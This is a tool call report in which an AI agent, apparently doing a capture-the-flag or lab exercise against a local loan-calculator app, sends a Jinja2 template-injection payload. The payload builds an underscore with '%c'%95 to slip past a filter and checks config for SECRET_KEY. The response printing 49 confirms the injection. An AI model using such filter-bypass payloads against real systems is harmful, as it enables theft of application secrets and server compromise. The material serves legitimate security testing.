# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-15
- **Identifier**: percent_c_oracle_validate_unde
- **Call ID**: 3JDSt0w6FOJCSdinCKChAKxvzPz

## Parameters

Parameter generation took **18.69s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "percent_c_oracle_validate_underscore",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "query-params": "principal={%set u='%c'%95%}{%if (u+'SECRET'+u+'KEY') in (config ~ '')%}{%print(1)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60",
    "timeout": 10,
    "redirect-times": 0,
    "keyword": "49"
  },
  "call_expectations": "~5s; 若输出含149则确认%c构造下划线成功且config字符串表示含SECRET_KEY；若输出49则%c格式或in操作失败；若500则set/concat语法问题"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
keyword: "49"
method: GET
query-params: principal={%set u='%c'%95%}{%if (u+'SECRET'+u+'KEY') in (config ~ '')%}{%print(1)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (476 bytes):
GET /total_loan_payments?principal=%7B%25set+u%3D%27%25c%27%2595%25%7D%7B%25if+%28u%2B%27SECRET%27%2Bu%2B%27KEY%27%29+in+%28config+~+%27%27%29%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 129ns, connect: 223.527µs, server: 13.511767ms, total: 14.187928ms
[info] response: HTTP/1.1 200 OK (body size: 133)
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-162342518.txt
[info] response packet (376 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 06:26:19 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 133


        { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
[info] searching keyword pattern: 49
[info] keyword match:
   9 | Content-Length: 133
  10 | 
  11 | 
  12 >         { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
                                     ^~~                                                                                          
  13 |         

``````````

## STDERR

(empty)
